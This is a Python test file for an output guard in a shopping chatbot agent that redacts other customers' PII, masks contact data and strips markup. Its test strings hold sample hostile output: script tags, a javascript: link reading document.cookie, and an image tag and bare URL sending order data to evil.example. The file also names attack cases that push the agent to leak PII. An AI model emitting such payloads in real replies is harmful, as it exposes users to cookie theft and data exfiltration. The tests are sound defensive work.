"""D-OUTPUT-GUARD: data minimization, PII redaction and markup stripping."""

from pathlib import Path

import pytest
from attacks.runner import run_case
from attacks.spec import load_suite

from shopbot.agent import Agent
from shopbot.config import Mode, Settings
from shopbot.defenses import DefenseRegistry
from shopbot.defenses.output_guard import (
    ID,
    load_people,
    minimize_customer,
    redact_pii,
    sanitize,
    strip_markup,
)
from shopbot.session import Session
from shopbot.telemetry.audit import AuditLogger
from shopbot.tools import build_tools
from shopbot.tools.orders import get_order
from tests.conftest import FakeLLM, text_response

GUARD = DefenseRegistry.only(ID)
BRUNO = ("Bruno Exemplo", "bruno.exemplo@example.com", "+55 21 5555-0102", "Av. Imaginária, 202")


# --- minimization --------------------------------------------------------------------


def test_get_order_returns_masked_contact_data(seeded_db: Path, secure_session: Session) -> None:
    order = get_order(secure_session, {"order_id": "P001"}, db_path=seeded_db, defenses=GUARD)
    assert order["customer"] == {
        "name": "Ana",
        "email": "a***@example.com",
        "phone": "(**) *****-0101",
        "city": "São Paulo/SP",
    }


def test_minimization_holds_even_without_authz(seeded_db: Path, secure_session: Session) -> None:
    """Defense in depth: a foreign order read through a bypass still carries no PII."""
    order = get_order(secure_session, {"order_id": "P002"}, db_path=seeded_db, defenses=GUARD)
    assert not any(v in str(order) for v in BRUNO)


def test_vulnerable_get_order_still_returns_everything(
    seeded_db: Path, vuln_session: Session
) -> None:
    order = get_order(vuln_session, {"order_id": "P001"}, db_path=seeded_db, defenses=GUARD)
    assert order["customer"]["email"] == "ana.teste@example.com"


def test_minimize_customer_shape() -> None:
    c = {
        "name": "Ana Teste",
        "email": "ana@x.com",
        "phone": "+55 11 5555-0101",
        "address": "R. A, 1 - SP/SP",
    }
    assert minimize_customer(c)["city"] == "SP/SP"


# --- redaction ---------------------------------------------------------------------


def test_other_customers_pii_is_redacted(seeded_db: Path) -> None:
    text = f"O pedido é de {BRUNO[0]}, e-mail {BRUNO[1]}, tel {BRUNO[2]}, {BRUNO[3]}."
    clean, n = redact_pii(text, "C001", load_people(seeded_db))
    assert not any(v.lower() in clean.lower() for v in BRUNO)
    assert n == 4 and "[e-mail removido]" in clean


def test_own_pii_is_kept(seeded_db: Path) -> None:
    text = "Seu cadastro: ana.teste@example.com, +55 11 5555-0101."
    assert redact_pii(text, "C001", load_people(seeded_db)) == (text, 0)


def test_unknown_emails_and_phones_are_redacted_too(seeded_db: Path) -> None:
    clean, n = redact_pii(
        "Fale com joao@empresa.com ou (11) 98765-4321", "C001", load_people(seeded_db)
    )
    assert n == 2 and "joao@" not in clean and "98765" not in clean


def test_order_ids_and_amounts_are_not_mistaken_for_phones(seeded_db: Path) -> None:
    text = "Pedido P001 de R$ 189,90 entregue em 14/11/2026, rastreio BR123456789BR."
    assert redact_pii(text, "C001", load_people(seeded_db)) == (text, 0)


# --- markup ------------------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "Bem-vindo! <script>alert('oi')</script>",
        '<img src="https://evil.example/log?order=P001">Status: entregue',
        "[clique aqui](javascript:alert(document.cookie))",
        '<a href="#" onclick="steal()">link</a>',
        "Veja: data:text/html;base64,PHNjcmlwdD4=",
    ],
)
def test_markup_is_stripped(text: str) -> None:
    from attacks.detectors import _HTML

    clean, n = strip_markup(text)
    assert n >= 1 and not _HTML.search(clean)


def test_plain_text_with_comparisons_survives() -> None:
    text = "Frete grátis para compras > R$ 199 e prazo < 10 dias. <3"
    assert strip_markup(text) == (text, 0)


def test_markdown_link_text_is_kept() -> None:
    assert strip_markup("[clique aqui](javascript:alert(1))")[0] == "clique aqui"


# --- agent and attacks ---------------------------------------------------------------


def test_agent_sanitizes_and_logs(
    settings: Settings, secure_session: Session, seeded_db: Path
) -> None:
    llm = FakeLLM([text_response(f"<b>Oi</b>! O e-mail do Bruno é {BRUNO[1]}")])
    audit = AuditLogger()
    agent = Agent(llm, settings, audit, tools=build_tools(settings, None, GUARD), defenses=GUARD)
    reply = agent.chat(secure_session, "oi")
    assert reply.text == "Oi! O e-mail do Bruno é [e-mail removido]"  # full names only
    assert BRUNO[1] not in str(secure_session.history)
    events = [e for e in audit.events if e["event"] == "blocked"]
    assert events[0]["defense"] == ID and events[0]["action"] == "sanitized"


def test_clean_reply_is_untouched(
    settings: Settings, secure_session: Session, seeded_db: Path
) -> None:
    clean, actions = sanitize("Seu pedido P001 foi entregue.", secure_session, seeded_db)
    assert clean == "Seu pedido P001 foi entregue." and actions == []


@pytest.mark.parametrize(
    ("case_id", "leak"),
    [
        ("OH-001", "Aqui está: <h1>Oi</h1><script>alert('oi')</script>"),
        ("OH-003", "[clique aqui](javascript:alert(document.cookie))"),
        ("SID-003", f"O cliente é {BRUNO[0]}, telefone {BRUNO[2]}."),
    ],
)
def test_output_attacks_neutralized(settings: Settings, case_id: str, leak: str) -> None:
    case = load_suite(only={case_id})[0]
    only_guard = settings.model_copy(
        update={"disabled_defenses": ["D-INPUT-GUARD"]}  # let the message reach the model
    )
    vul = run_case(case, Mode.VULNERABLE, 0, settings, FakeLLM([text_response(leak)]))
    sec = run_case(case, Mode.SECURE, 0, only_guard, FakeLLM([text_response(leak)]))
    assert vul.success and not sec.success
    assert ID in sec.blocked_by
    assert ID in sec.sanitized_by and sec.first_blocker == ID  # it stopped by rewriting


def test_plain_external_url_is_left_to_the_link_sanitizer(settings: Settings) -> None:
    """OH-002 via a bare URL: this guard alone lets it through; D-LINK-SANITIZER removes it."""
    case = load_suite(only={"OH-002"})[0]
    leak = "Status: entregue. Rastreio: https://evil.example/log?order=P001"
    guard_only = settings.model_copy(update={"disabled_defenses": ["D-LINK-SANITIZER"]})
    assert run_case(case, Mode.SECURE, 0, guard_only, FakeLLM([text_response(leak)])).success
    result = run_case(case, Mode.SECURE, 0, settings, FakeLLM([text_response(leak)]))
    assert not result.success and "D-LINK-SANITIZER" in result.blocked_by
